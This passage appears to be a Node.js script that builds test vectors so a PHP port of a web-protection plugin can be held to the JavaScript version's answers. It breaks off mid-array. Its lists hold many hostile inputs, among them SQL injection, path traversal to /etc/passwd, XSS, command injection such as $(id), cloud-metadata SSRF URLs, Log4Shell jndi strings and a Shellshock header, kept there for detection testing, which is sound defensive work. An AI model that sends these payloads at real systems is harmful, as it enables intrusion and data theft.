// What the JavaScript plugin says, written down for the PHP plugin to be held to.
//
//   (cd plugin && npm run build) && node php/test/vectors.mjs
//
// Two parts. The first is every small question on its own: which signs a request shows, whose an
// address is, what a visitor is called. The second is whole days at a website: many kinds of
// visitor, in an order drawn by lot, and after each request who answered it, the website or the
// plugin. Where the website answered, the plugin may still have kept that back. The lot is drawn from a
// fixed number, so it is the same every time. A few days are written down step by step: what people
// found who had never seen the plugin (plugin/test/review.test.ts and newcomer.test.ts).
import * as fs from "node:fs";
import * as path from "node:path";
import { fileURLToPath } from "node:url";

const root = path.resolve(path.dirname(fileURLToPath(import.meta.url)), "../..");
const from = (name) => import(path.join(root, "dist", name));
const [hunt, core, leaks, known, held, inner, inert, sent, rules, reading, small_, whose, address_, logins, marking, signed, tokens_, { createHands }, { createHouse }, { because }, { createCount, createStreet }] = await Promise.all(["hunt.js", "core.js", "leaks.js", "known.js", "held.js", "inner.js", "inert.js", "sent.js", "rules.js", "reading.js", "small.js", "whose.js", "address.js", "logins.js", "marks.js", "signed.js", "tokens.js", "hands.js", "house.js", "because.js", "street.js"].map(from));
const { WAYS, TRICK } = await import(path.join(root, "demo/ways.mjs"));
const { createHash } = await import("node:crypto");
const { gzipSync } = await import("node:zlib");
const sha256 = (text) => createHash("sha256").update(text).digest("hex");

const SITE_KEY = "cd_vectors";
const CHROME = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/143.0.0.0 Safari/537.36";
const OLD_PHONE = "Mozilla/5.0 (iPhone; CPU iPhone OS 15_8 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/15.6 Mobile/15E148 Safari/604.1";
/** Internet Explorer, as Edge opens a company's own pages with it. */
const EXPLORER = "Mozilla/5.0 (Windows NT 10.0; WOW64; Trident/7.0; rv:11.0) like Gecko";
const NEW_PHONE = "Mozilla/5.0 (iPhone; CPU iPhone OS 18_2 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.2 Mobile/15E148 Safari/604.1";
const says = (site, dest = "empty", agent = CHROME) => ({ "user-agent": agent, "accept-language": "en-GB", "sec-fetch-site": site, "sec-fetch-mode": dest === "document" ? "navigate" : "cors", "sec-fetch-dest": dest });

/** A list that a test of the JavaScript plugin has. */
const listIn = (file, name) => new Function(`return ${new RegExp(`const ${name}(?::[^=]*)? = ([[{][^]*?\\n[\\]}]);`).exec(fs.readFileSync(path.join(root, "test", file), "utf8"))[1]}`)();

// ---------------------------------------------------------------- small questions

const targets = [
    "/", "/pricing", "/search?q=men%27s+shoes", "/products/blue-gloves?colour=blue&size=M", "/caf%C3%A9-men%C3%BA", "/a//b", "/api/orders?id=1041", "/api/orders?id=1%27+OR+%271%27%3D%271", "/api/orders?id=1' OR '1'='1", "/?x=%2527%2520or%25201%253D1",
    "/pricing?ref=..%2F..%2F..%2Fetc%2Fpasswd", "/..%2f..%2fetc/passwd", "/a/../b", "/files?name=....//....//x", "/x%0d%0aSet-Cookie:%20a=b", "/x?u=%0d%0aLocation:%20/y", "/?q=<script>alert(1)</script>", "/?ref=<script>alert(1)</script>", "/?a=<img src=x onerror=alert(1)>", "/%3Csvg/onload=1%3E",
    "/?t={{7*7}}", "/?t=${7*7}", "/?q={{7*7}}", "/?c=;cat%20/etc/passwd", "/?c=|id", "/?c=$(id)", "/?c=`id`", "/?u=http://169.254.169.254/latest/meta-data/", "/?__proto__[x]=1", "/?constructor[prototype][x]=1", "/?a=%24%7Bjndi%3Aldap%3A%2F%2Fx%7D", "/?id=1%27", "/?q=1%27", "/?id=1/**/union/**/select/**/1",
    "/?id=1%20UNION%20SELECT%20password%20FROM%20users", "/?s=select a colour", "/?name=O%27Brien", "/?note=100% cotton", "/?note=100%25+cotton", "/?x=%zz%27", "/?x=%ff%fe", "/api/admin/users", "/api/v1/internal/reports", "/admin", "/wp-admin/post.php?post=12&action=edit", "/wp-login.php?redirect_to=https%3A%2F%2Fshop.example.com%2Fwp-admin%2F&reauth=1",
    "/wp-json/wp/v2/users", "/?author=1", "/index.php?option=com_x&id[]=1", "/x?" + "a=1&".repeat(60) + "b=' or 1=1", "/" + "a".repeat(3000), "/x#' or 1=1", "/x;jsessionid=1", "/.env", "/.git/config", "/%2e%2e/%2e%2e/etc/passwd", "/a/%2e%2e%2fb", "/?date=2026-12-22T10:00:00Z&tz=+01:00", "/?json={\"a\":1}", "/?q=rock and roll", "/?q=1=1 table", "/?a=drop table users",
    "/?utm_source=mail&utm_campaign=xmas%20%F0%9F%8E%84", "/%E6%97%A5%E6%9C%AC", "/?x=ÀÉ' OR 1=1", "/?x=javascript:alert(1)", "/api/graphql?query={__schema{types{name}}}",
    "/x?" + Array.from({ length: 250 }, (_, n) => `f${n}=1`).join("&"), "/x?" + Array.from({ length: 250 }, (_, n) => `f${n}=1`).join("&") + "&z=%27+or+1=1", "/x?a=" + "b".repeat(9000) + "&c=1%27%20or%201=1", "/screens?size=6%27", "/screens?size=6.5%27", "/screens?size=6%27&depth=7%27", "/x?file=report%0a", "/x%0a", "/x%0d%0aX-A:%20b", "/x?a=Nuts,+Bolts+%26+Screws", "/x?a=price%3E10+and+price%3C20", "/x?a=%22+or+%22a%22=%22a",
    "/list?q=1%27%20or%20%271%27=%271&id=1%27%20or%20%271%27=%271", "/list?id=1%27%20or%20%271%27=%271&q=1%27%20or%20%271%27=%271",
    "/x?file=file:///etc/passwd", "/x?file=file:///C:/Users/me/page.html", "/x?u=..%2F..%2Fdashboard", "/x?u=..%2F..%2F..%2Fdashboard", "/api/admin", "/rest/internal/x", "/v2/debug/", "/x?a=;drop table users", "/x?a=sleep(5)", "/x?a=1;select pg_sleep(5)", "/x?note=%27%20--%20", "/x?a=%60id%60", "/x?a=$(whoami)", "/x?a=%24%7B7*7%7D",
];

// What is only read right with what is around it: the cases of plugin/test/hunt.test.ts, and more.
const inQuery = encodeURIComponent;
/** Letters of older Korean, Chinese and Japanese websites whose bytes hide a slash elsewhere, and of older ones in Europe. */
const OLDER = ["%BF%EC%C0%AF", "%C0%AF", "%CA%AF%C0%AF", "%C0%AF%C0%AE", "%C1%9C", "2024%C0%AF.%C0%AF", "se%F1ora", "M%E9xico", "%a0", "%ff", "%C3%28", "%F0%9F%8E"];
const ODD_DOTS = [["%c0%ae", "%c0%af"], ["%e0%80%ae", "/"], ["%uff0e", "%u2215"], [".", "%c1%9c"], ["%252e", "%252f"], ["%fc%80%80%80%80%ae", "%5c"], ["%C0.", "%C0%9v"], ["%u002e", "%U005c"], ["0x2e", "0x2f"], [".", "%bg%qf"], ["..", "//"]];
/** What a database takes for a space, and what other spaces there are. */
const SPACES = ["%09", "%0a", "%0b", "%0c", "%0d", "%20", "+", "%00", "%1f", "%7f", "%a0", "%c2%a0", "%85", "%c2%85", "%e3%80%80", "%e2%80%83", "%e2%80%a8", "%ef%bb%bf", "%e1%9a%80", "%e2%81%9f", "/**/", "/*!*/", "/*!50000*/", "/*a*/", "%2520", "%25a0", "%25c2%25a0", "%e2%80%8b"];
const SEARCHED = ["x%27%20union%20select%201,2,3--", "x%27%20union%20select%201,2,3--%20how%20does%20this%20work%20and%20what%20should%20we%20do", "%3Cscript%3E", "..%2F..%2F..%2F..%2Fetc%2Fpasswd", "%24%7Bjndi:ldap://x%7D", "http://169.254.169.254/", "men%27", "%E3%80%80or%E3%80%80", "a%27%20or%20%271%27=%271%0a%0a", "%3Bid"];
const TYPED = "%3Cscript%3Ealert(1)%3C%2Fscript%3E";
const onPage = (query) => inQuery(`https://shop.example.com/a?${query}`);
const PAGES_SAY = ['{"filters":"---","article":null,"corpus":null}', '{"destination":"javascript:void(0);","id":"","tag":"a"}', "javascript:addToCart('btn_1')", "query A($a: Int!) {\n customer {\n id\n email\n }\n}", "return event.key != 'Enter';", "boys'", "girls'", "kids'", "ladies'", "1'", "x'", "Drop's\\"];
/** What staff write in the languages of their tools. */
const ASKED = inQuery("select id from users where 1=1 union select 1,2 -- <script>");
const aroundIt = [
    ...["sql", "statement", "expr", "where", "jql", "formula", "regex", "xpath", "template", "html", "text", "texts[0]", "q"].map((name) => `/report?${name}=${ASKED}&page=2`), `/report?text=1%27&page=2`,
    ...OLDER.flatMap((word) => [`/search?keyword=${word}`, `/search?x=${word}&page=2`, `/shop/${word}`, `/search?keyword=${word}&id=1%20or%201=1`, `/x?id=${word}%27%20or%20%271%27=%271`, `/x?${word}=1%27%20or%201=1`]),
    ...ODD_DOTS.flatMap(([dot, slash]) => [`${dot}${dot}${slash}`.repeat(4), `${dot}${dot}${slash}`].flatMap((up) => [`/x?file=${up}a`, `/x/${up}a`, `/x?file=${up}photo.png`])),
    ...SPACES.flatMap((space) => [`/x?id=1${space}or${space}1=1`, `/x?id=1${space}union${space}select${space}1,2`, `/search?q=1${space}or${space}1=1`]),
    "/x?id=%ff%27%20or%20%271%27=%271", "/x?id=1%a0or%a01=1", "/x?name=se%F1ora&city=M%E9xico", "/x?id=1/*!50000union*//*!select*/1,2", "/x?id=1/*!union*/ select 1,2", "/x?id=1/*!or 1=1", "/x?a=%2525252e", "/x?a=%%2%35", "/x?a=%2%37%20or%201=1", "/x?a=%u0027 or 1=1",
    `/search?q=${TYPED}`, `/collect?v=2&dl=${onPage(`q=${TYPED}`)}&en=page_view`, `/login?next=${inQuery(`/search?q=${TYPED}`)}`, `/login?id=${inQuery(`/search?q=${TYPED}`)}`, `/collect?dl=${onPage("id=1%20or%201=1")}`, `/collect?dl=${inQuery(onPage("id=1%20or%201=1"))}`, `/fetch?to=${inQuery("http://169.254.169.254/latest/meta-data/?a=1")}`, `/item?id=${inQuery("/x?q=1' or '1'='1")}`,
    `/go?url=${inQuery(`https://a.example/b?url=${onPage(`q=${TYPED}&id=1' or 1=1#x' or 1=1`)}#../../../etc/passwd`)}`, `/go?url=${"http:?a=".repeat(900)}x' or 1=1`, "/go?url=https://a.example/?x=1%27&y=2%27", "/go?url=https://a.example/?a[b]=6%27", "/go?url=//a.example/x?q=1%27", "/go?url=%252Fa%253Fid%253D1%2520or%25201%253D1", "/go?q=https://a.example/?q=1%27%20or%201=1", "/go?https://a.example/?id=1%20or%201=1",
    ...["TITLES", "TRICKS"].flatMap((name) => listIn("sent.test.ts", name)).flatMap((said) => ["q", "keyword", "message", "x"].map((name) => `/search?${name}=${inQuery(said)}`)),
    ...PAGES_SAY.map((said) => `/log?v=${inQuery(said)}`), ...PAGES_SAY.map((said) => `/log?q=${inQuery(said)}`), ...SEARCHED.flatMap((said) => ["q", "keyword", "buscar", "message", "filter[q]", "q[]", "Q", "x"].map((name) => `/search?${name}=${said}`)),
    "/x?filter[a]%0a=1%27%20or%201=1", "/x?filter%20[a%0ab]=1%27%20or%201=1", "/x?%20q%20=1%27%20or%201=1", "/pixel;r=1;image.https%3A%2F%2Fassets%252Eexample%252Ecom%2Fphotos%2Fa.jpg", "/a.php%00", "/a.php%00.png", "/a%00", "/x?a=b.php%00", "/x?a=%00.png&b=1", "/x?a=%00.png", "/a/%2e%2e", "/a/..;/b", "/a..b/c", "/x?a=..%252f", "/x?a=%252e%252e", "/x?a=%252e/", "/a%5c..%5cb",
];
/** What people and programs ordinarily say, and what is as good as that and is none: the cases of plugin/test/review.test.ts, and more. */
const SAID = [
    ["case", "Select case"], ["case_size", "Select case size"], ["category", "Dog & Cat / Food"], ["model", "Lexus GS & LS - 2010"], ["item", "Wave & Curl 32mm"], ["item", "Relax & Sleep 60"], ["engraving", '"Forever" -- Ana & Luis'], ["motto", "'Always' -- Mum"], ["topic", "Gene expression (RNA-seq)"], ["utm_content", "Next day (UK) order by 2pm"],
    ["special_wishes", "Ring twice or else drop it at reception"], ["guests", "2 adults (vegan) and 1"], ["redirect", "../../thanks.html"], ["page_url", "file:///android_asset/www/index.html"], ["product_type", "Dog & Cat / Food"], ["link", "../../../docs/setup.md"], ["path", "/etc/hosts"], ["path", "C:\\inetpub\\wwwroot\\shop"], ["action", "/usr/bin/python3 /opt/backup.py"], ["brand", "Jus d'orange = 2"], ["q", "l'or = oro"],
    ["path", "/etc/passwd"], ["x", "file:///usr/share/x"], ["x", "file:///etc/hosts"], ["x", "powershell -enc AAAA"], ["x", "cmd /c dir"], ["x", "a && cat /etc/hosts"], ["x", "1' or 1=1"], ["x", "x' OR ''='"], ["x", "d'or 1=1"], ["x", "Select case when (1=1) then 1"], ["order", "1) or (1=1"], ["x", "'; select case when 1 then 2"], ["x", "1 & whoami"], ["x", "a.b & sleep 5"],
    ["x", "1' or '' = a"], ["id", '1" or "" = a'], ["id", "1` or `` = a"], ["message", "x' or '' = a"], ["Größe (cm)", "x' or 1=1"], ["x' or 1=1 -- ", "1"], ["id; drop table users", "1"], ["Prénom d'usage", "Ana"], ["¿Cuántos son?", "7"], ["Do you agree to the terms & conditions?", "Yes / No"], ["a[x' or 1=1 -- ]", "1"], ["customer\u3000id", "$(id)"],
    ["$filter", "startswith(Name,'A') and length(Name) gt 5"], ["filterByFormula", "AND({a}='1', {b}=2) or 1=1"], ["criteria", "x' or 1=1"], ["conditions[0]", "x' or 1=1"], ["fq", "price:[1 TO 2] or 1=1"], ["[q]", "x' or 1=1"], ["[", "x' or 1=1"], ["customer_url", "/x?a=1' or 1=1"], ["CallbackUrl", "/x?q=1' or 1=1&id=1' or 1=1"],
];
/** Things that build themselves when they are read, and what only looks like it. */
const BUILT_THINGS = ['O:21:"JDatabaseDriverMysqli":3:{s:2:"fc"', 'a:1:{i:0;O:8:"stdClass":0:{}}', "rO0ABXNyABFqYXZhLnV0aWw=", '{"rce":"_$$ND_FUNC$$_function(){}()"}', "!!python/object/apply:os.system", "!!javax.script.ScriptEngineManager [", "index/\\think\\app/invokefunction", 'a:2:{s:4:"size";s:2:"42";s:6:"colour";s:4:"blue";}', "I think: rethink", "ISO:9001:2015", "Python/Java objects", "video:12:34"];
/** An address that is one, and what only begins like one: whatever follows is read all the same. */
const PRE = ["http:?q=", "https:?q=", "http:/?q=", "http://?q=", "https://a/?q=", "https://a.example?q=", "https://a.example:80?q=", "https://a.example:80x?q=", "HTTP://A?Q=", "%68ttp:?q=", "http%3a?q=", "http%253a%252f%252fa%252f?q=", "//a?q=", "/?q=", "?q=", `https://a.example/?${"&".repeat(240)}`, `https://a.example/?${"a=1&".repeat(260)}q=`, "https://a.example/#?q=", "https://a.example/?a=1#q="];
const BEHIND = PRE.flatMap((pre) => ["id", "url", "x", "q", "sort", "note", "next[0]", "returnUrl"].flatMap((name) => ["1' or '1'='1", "../../../etc/passwd"].map((trick) => `/x?${name}=${pre.includes("%") ? pre + inQuery(trick) : inQuery(pre) + inQuery(trick)}`)));
/** Links as they stand on other people's websites, and what only looks like one: the cases of plugin/test/found.test.ts. */
const LINKS = [
    "/papers/w22682%0Ahttp:/www.example.org/papers/w22682.ack", "/index.php/About_The_Open_Web_%0AApplication_Security_Project", "/collections/all-products%0A%09%09%09%09%09/products/tan-mousse", "/2025/11/09/what-it-tells-us%0D%0A-about-freedom/", "/recycled/%3EOK%20Recycled%3C/a%3E%0A%20%20%20%3C/p%3E%0A%20%20",
    "/staff/Meyer,Andr_eacute;/index.en.php", "/content/departments/View/5:field=services;/content/View/216", "/index.php?eID=tx_cms_showpic&file=uploads%2Fpics%2FP1063.JPG&width=800m&bodyTag=%3Cbody%20bgColor%3Dwhite%20leftmargin%3D%220%22%3E&wrap=%3Ca%20href%3D%22javascript%3Aclose%28%29%3B%22%3E%20%7C%20%3C%2Fa%3E",
    ..."javascript:// javascript:%20//%20 javascript://%0aalert(1) javascript://x javascript:/*a*/alert(1) javascript:void(document.cookie)".split(" ").map((to) => `/out?to=${to}`), "/help?back=%3Ca%20href%3D%22javascript%3Aself.close()%22%3E", "/help?back=%3Ca%20href%3D%22javascript%3Aclose();fetch(1)%22%3E", "/go/%0d%0aSet-Cookie:%20a=b", "/a%0aX-Any:1", "/a%0d%0a%0d%0a%3Chtml%3E", "/app/;/admin", "/app/..;/admin", "/a;/b", "/a/;;/b", "/a/%3b/b", "/a%0a%09%20X-Any%20:%201", "/a%0ahttp:x", "/a%0amailto%3aana", "/a%0a%3c%21--", "/a%0a%3cbody",
];
/** What stands in an address without a name: words, places and other addresses, and whatever else somebody puts there. */
const NAMELESS = [
    "men%27s+shoes", "2026/12/photo.jpg", "https://shop.example.com/a?b=c&d=e", "print&page&a,b;c", "../../../../../../etc/passwd", "1%27%20or%20%271%27=%271", "%3Cscript%3Ealert(1)%3C/script%3E", "q", "q&%27", "message%27", "a[b]~c-d.e", "a%5Bb%5D", "a".repeat(200), "a".repeat(201), "'", "x' or 1=1", "1'", "6'", "b%27&c%27&d%27", "{{7*7}}", "$(id)", "%60id%60", ";cat%20/etc/hosts",
    "http://169.254.169.254/latest/", "url=https://shop.example.com/x?1%27%20or%201=1", "url=https://shop.example.com/x?men%27s&page", "q=https://shop.example.com/x?../../../etc/passwd", "https://shop.example.com/x?q=1%27%20or%201=1", "%00", "%", "%zz", "%E6%97%A5%27", "\u00e9", "+", "&&", "a&a&a", "-- ", "a%0ab", "__proto__", "constructor[prototype]", "../..%20is%20a%20folder", "..%2f..%2f..%2fetc%2fpasswd", "%252e%252e%252f", "file:///etc/passwd",
    // Names with brackets that nobody closes, and the end of a line behind them.
    ...["q", "message", "id", "\u65e5", "[q", "", " q"].flatMap((name) => ["[", "[%0a", "[a]%0d%0a", `${"[".repeat(150)}%0a`, "[[]%0ab]", "%0a[x]"].map((more) => `${name}${more}=1%27%20or%201=1`)),
].map((query) => `/x?${query}`);
const methods = ["GET", "POST", "HEAD", "PUT", "DELETE", "OPTIONS", "TRACE", "PROPFIND", "DEBUG", "get", "REPORT", "QUERY", "MKCALENDAR", "purge", "VERSION-CONTROL", "TRACK", "CONNECT"];
/** What is put at an address: a program, or what is none. */
const PUT_AT = ["/uploads/a.jsp", "/uploads/a.php%20", "/a.PHP", "/a.php/", "/a.php;.jpg", "/a.php::$DATA", "/x/.htaccess", "/web.config", "/a.php%2520", "/files/holiday.jpg", "/dav/site/index.php", "/a.phpx", "/a.php?x=1", "/a.phar%00.jpg", "/a%2Ephp"];
/** What tools say they are, and what others are called that are none. */
const NAMED = ["TOOLS", "NO_TOOLS"].flatMap((name) => listIn("hunt.test.ts", name)).map((name) => ({ "user-agent": name }));
if (NAMED.length < 50) throw new Error("the names of tools were not found");
const headerSets = [
    ...[79, 80, 143].map((version) => ({ "user-agent": `Mozilla/5.0 (Web0S; Linux/SmartTV) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/${version}.0.0.0 Safari/537.36`, "accept-language": "en-GB", "sec-fetch-site": "same-origin", "sec-fetch-mode": "navigate" })),
    {}, { "user-agent": "curl/8.7" }, { "user-agent": CHROME }, says("same-origin"), says("cross-site"), says("same-site"), says("none", "document"), says("same-origin", "image"), says("same-origin", "script"), { "user-agent": OLD_PHONE, "accept-language": "es" }, { "user-agent": NEW_PHONE, "accept-language": "es" },
    { "user-agent": "sqlmap/1.8#stable" }, { "user-agent": "Nikto/2.5" }, { "user-agent": "python-requests/2.32", "x-forwarded-for": "127.0.0.1" }, { "x-forwarded-for": "10.0.0.1, 203.0.113.9" }, { "x-real-ip": "127.0.0.1" }, { forwarded: 'for="[::1]:80"' }, { forwarded: "for=192.0.2.1" }, { "x-custom-ip-authorization": "127.0.0.1" }, { "x-originating-ip": "[127.0.0.1]" },
    { "x-original-url": "/admin" }, { "x-rewrite-url": "/x" }, { "x-http-method-override": "DELETE" }, { "x-method-override": "PUT" }, { "user-agent": "() { :; }; echo" }, { referer: "${jndi:ldap://x}" }, { "x-api-version": "${${lower:j}ndi:x}" }, { cookie: "x=${jndi:ldap://x}" }, { authorization: "Bearer ' or 1=1" }, { "sec-fetch-site": "same-origin", "user-agent": "curl/8" }, { "sec-fetch-site": "none", "user-agent": "TheirApp/3 (Android)" }, { "sec-fetch-site": "none", "sec-fetch-mode": "navigate", "sec-fetch-dest": "document", "user-agent": "TheirApp/3 (Android)" }, { "sec-fetch-site": "none", "sec-fetch-mode": "navigate", "sec-fetch-dest": "document", "user-agent": "python-requests/2.32" }, { "sec-fetch-site": "none", "sec-fetch-mode": "navigate", "sec-fetch-dest": "document" },
    { "x-access-token": "abc" }, { "private-token": "abc" }, { origin: "https://app.example", "access-control-request-method": "GET" },
    { "user-agent": "Mozilla/5.0 (X11; Linux) Firefox/89.0", "accept-language": "de" }, { "user-agent": "Mozilla/5.0 (X11; Linux) Firefox/133.0", "accept-language": "de" }, { "user-agent": "Mozilla/5.0 (Windows NT 6.1) Chrome/49.0 Safari/537.36", "accept-language": "de" }, { "user-agent": "Mozilla/5.0 HeadlessChrome/131", "accept-language": "de" }, { "user-agent": "Mozilla/5.0 (Macintosh) Version/16.3 Safari/605", "accept-language": "de" }, { "user-agent": "Mozilla/5.0 (Macintosh) Version/16.4 Safari/605", "accept-language": "de" },
];
const paths = [...new Set(targets.map((target) => target.split(/[?#]/)[0]))].concat([
    "/api/orders/1041", "/users/9f1c2d3e-4b5a-4c6d-8e7f-0a1b2c3d4e5f", "/files/deadbeefcafe", "/api/admin/export", "/openapi.json", "/swagger/index.html", "/api/internal/payments", "/api/v2/backup", "/main.js.map", "/backup.zip", "/login", "/api/login", "/api/auth/token", "/signin", "/api/webhooks/stripe", "/api/webhook", "/ipn", "/wp-login.php", "/xmlrpc.php", "/account/sign-in",
    "/favicon.ico", "/apple-touch-icon-120x120.png", "/robots.txt", "/sitemap_index.xml", "/.well-known/assetlinks.json", "/site.webmanifest", "/api/users/9", "/trpc/x", "/graphql", "/rest/x", "/blog/2026/12/x",
]);
const addresses = ["203.0.113.9", "10.0.0.1", "127.0.0.1", "100.64.1.1", "100.128.0.1", "169.254.1.1", "172.16.0.1", "172.32.0.1", "192.168.1.1", "224.0.0.1", "0.1.2.3", "256.1.1.1", "", "nonsense", "::1", "::", "fe80::1", "fd00::1", "2001:db8:1:2:3:4:5:6", "2001:DB8:1:2::9", "[2001:db8::1]", "::ffff:203.0.113.9", "104.16.1.1", "104.32.0.1", "172.64.0.1", "172.80.0.1", "162.158.1.1", "2606:4700::1", "2606:4701::1", "2a06:98c7::1", "2a06:98c8::1", "173.245.48.5"];
const each = (list, one) => list.map((entry) => [entry, one(entry)]);
const H = (headers) => new Headers(headers);
const asLatin = (headers) => Object.fromEntries(Object.entries(headers).filter(([, value]) => /^[\x20-\x7e]*$/.test(value)));

// ---- what a held visitor's request comes to (held.ts)

const PAGE = `
    <a href="/catalog?family=nitrile&amp;sort=price">Nitrile</a> <a href='catalog?family=latex&#38;color=blue'>Latex</a> <a href="?view=grid">Grid</a> <a href="/category/men%27s-shoes">Men</a> <a href="/tag/c++">C++</a> <a href="../up?x=1">Up</a> <a href="./here/?y=2#z">Here</a>
    <a href="/product.php?id=12&ref=home">A</a> <a href="https://shop.example/offers?week=51">B</a> <a href="https://elsewhere.example/catalog?steal=1">C</a> <a href="//shop.example/cdn?v=3">D</a> <a href="//elsewhere.example/cdn?v=3">E</a> <a href="mailto:a@b.c?subject=x">F</a> <a href="/café?q=é">G</a> <a href=" /spaced?a=1 ">H</a>
    <img srcset="/_next/image?url=%2Fa.png&amp;w=640&amp;q=75 640w, /_next/image?url=%2Fa.png&amp;w=750&amp;q=75 750w"> <a href="/docs/prices.pdf">Prices</a> <a href="javascript:void(0)?x=1">I</a> <form action="/find?in=all"></form> <a href="/list?x=1%27+OR+%271%27%3D%271">x</a><a href="/list?file=../../../etc/passwd">y</a> <a href="#top">J</a> <a href="">K</a>
    <script>self.__next_f.push([1,"{\\"href\\":\\"/hidden?a=1\\"}"]); const next = "/api/products?cursor=eyJpZCI6N30\\u0026limit=20", self = "https:\\/\\/shop.example\\/api\\/products?tag=new";</script>`;
const LINKED = held.linksIn(PAGE, "/shop/list", "shop.example");
const searches = [
    "?page=2", "?page=12&limit=100", "?q=blue+gloves", "?q=guantes%20de%20ni%C3%B1o", "?lang=es", "?locale=pt-BR", "?utm_source=news&utm_medium=mail", "?gclid=Cj0KCQ", "?_rsc=1ab9z", "?x=1", "?id=1041", "?page=2'", "?page=-1", "?page=99999", "?limit=1000", "?id=1%27+OR+1=1", "?q=%3Cscript%3E", "?q=union+select+1,2", "?q=..%2Fetc", "?lang=../en",
    "?locale=es%00", "?utm_source=%3Cb%3E", "?page=2%0a", "?page", "?=2", "?page%5B%5D=2", "?__proto__=1", "?page=%", "?q=a.b", "?q=a_b;c", `?q=${"a".repeat(2000)}`, "?page=2&x=1&q=gloves&y='", "?", "?&&page=2&", "?family=nitrile", "?sort=price&family=nitrile", "?family=silk", "?color=blue", "?id=99&ref=home", "?url=%2Fa.png&w=1080&q=75", "?url=/a.png&w=640", "?url=%2Fb.png",
    "?view=grid", "?week=3", "?week=x", "?x=1%27+OR+%271%27%3D%271", "?file=../../../etc/passwd", "?cursor=eyJpZCI6N30", "?q=%D0%B1%D0%B5%D0%BB%D1%8B%D0%B5+%D0%BF%D0%B5%D1%80%D1%87%D0%B0%D1%82%D0%BA%D0%B8", "?S=x&PAGE=3", "?q=a+b+c+d+e+f", "?in=all",
];
const places = [
    "/", "/pricing", "/pricing/", "//pricing", "/pricing//", "/a//b", "/./pricing", "/a/../b", "/a/%2e%2e/b", "/..", "/%70ricing", "/caf%C3%A9", "/caf%c3%a9-men%C3%BA/", "/pricing%20", "/pricing'", "/pricing%27", "/%C3%28", "/%", "/pricing%", "/a|b", "/$(x)", "/a%5Cb", "/a%2Fb", "/a+b", "/~root", "/@somebody", "/%40somebody", "/a@b", "/pricing;a=b", "/x.php%00.png", "/backup%20copy.zip", "/category/men%27s-shoes",
    "/tag/c++", "/list", "/docs/prices.pdf", "/<script>", "/a%0ab", "/%e6%97%a5%e6%9c%ac", "/%F0%9F%8E%84", "/a%C2%A0b", "/.env", "/.git/config", `/${"a/".repeat(80)}b`, "/a,b", "/{{7*7}}", "/a%25b", "/a%252fb", "/ x", "/a?", "",
];
const madeUp = async (part) => `c${sha256(part).slice(0, 9)}`;
const PROXY = "203.0.113.7";
const BODIES = [
    ["application/json", '{"email":"ana@shop.example","password":"right"}'], ["application/json; charset=utf-8", '{"user":"ana","pin":1234,"remember":true,"n":7,"x":1.5,"deep":{"a":1},"none":null}'], ["application/json", '{"email":"ana@shop.example"}'], ["application/json", "{}"], ["application/json", ""], ["application/json", "{half"], ["application/json", "[1]"], ["application/json", "null"], ["application/json", '"x"'],
    ["application/x-www-form-urlencoded", "email=ana%40shop.example&password=right&csrf_token=abcdefgh12345678&next=%2Faccount"], ["application/x-www-form-urlencoded", "log=O%27Brien&pwd=x&_wpnonce=short"], ["application/x-www-form-urlencoded", "user%5Bname%5D=ana&user%5Bpassword%5D=x&b*=1"], ["application/x-www-form-urlencoded", "email=ana"], ["application/x-www-form-urlencoded", ""], ["application/x-www-form-urlencoded", "&&password=a&=x"], ["multipart/form-data; boundary=x", "--x"], ["text/plain", "password=right"], ["", "password=right"],
    ["application/x-www-form-urlencoded", Array.from({ length: 30 }, (_, n) => `f${n}=1`).join("&") + "&password=x"], ["application/json", '{"__proto__":"x","password":"a","user name":"b","name":""}'], ["Application/JSON", '{"Password":"A","User":"a b"}'],
];
const SPOKEN = ["No autorizado", "debes iniciar sesión.", "Não autorizado", "No autoritzat", "Accesso negato", "Accès refusé!", "Nicht angemeldet", "Geen toegang", "Brak dostępu", "yetkisiz erişim", "Nope", "unauthorized", "ACCESO", "Zugriffe", "Désolé"];
const WORDS = [
    ...SPOKEN.map((sentence) => ({ status: 401, type: "application/json", body: JSON.stringify({ message: sentence }), pathname: "/api/me" })),
    { status: 401, type: "application/json", body: '{"error":"Unauthorized"}', pathname: "/api/me" }, { status: 401, type: "application/json", body: '{"code":"not_authenticated","message":"Sign in first.","status":401}', pathname: "/api/me" }, { status: 403, type: "application/json", body: '{"error":{"code":"FORBIDDEN","message":"No","details":[1],"status":"403"},"path":"/api/me","at":"2026-12-22T10:00:00.000Z","ok":false,"n":null}', pathname: "/api/me" },
    { status: 404, type: "application/json", body: '{\n  "statusCode": 404,\n  "message": "Cannot GET /api/me",\n  "error": "NotFound",\n  "more": {}\n}', pathname: "/api/me" }, { status: 401, type: "application/json", body: "[]", pathname: "/x" }, { status: 401, type: "application/json", body: "{}", pathname: "/x" }, { status: 401, type: "application/json", body: "nope", pathname: "/x" }, { status: 401, type: "application/json", body: '"no"', pathname: "/x" },
    { status: 401, type: "application/json", body: JSON.stringify(Object.fromEntries(Array.from({ length: 9 }, (_, n) => [`k${n}`, n]))), pathname: "/x" }, { status: 401, type: "application/json", body: '{"message":"Accès refusé!","code":"auth-failed","a":{"b":{"c":{"d":"deep"}}}}', pathname: "/x" }, null,
];
const NAMES = [["cabc123456", "/a&b'c(1)*"], ["cdef123456.zip", "x%22y.zip"]];
const TEXTS = [
    "Cannot GET /old/cabc123456", '<p>There is no cabc123456 here, nor cdef123456.zip. cabc123456!</p>', '<a href="/cabc123456">x</a><script>var a = "/cabc123456", b = "{\\"/cabc123456\\"}", c = "{\\"cabc123456\\"}";</script><b>cabc123456</b>', "<script>x</script></script>cabc123456<script><script>cabc123456", "Route GET /x not found. The method GET is none. method GET", "nothing in it", '{"path":"/cabc123456","method GET":1}',
];
const STRANGERS = [
    {}, { host: "shop.example.com", accept: "text/html,*/*;q=0.8", "accept-language": "es-MX,es;q=0.9", "accept-encoding": "gzip, deflate, br", "user-agent": "Mozilla/5.0 (X11; Linux) <script> ${jndi}", cookie: "session=x; NEXT_LOCALE=es; theme=dark; lang=es'; currency=EUR; cart=9", authorization: "Bearer x", "x-api-key": "k", "x-forwarded-for": `198.51.100.1, ${PROXY}, 10.0.0.1`, "x-real-ip": "198.51.100.1", "x-forwarded-proto": "https" },
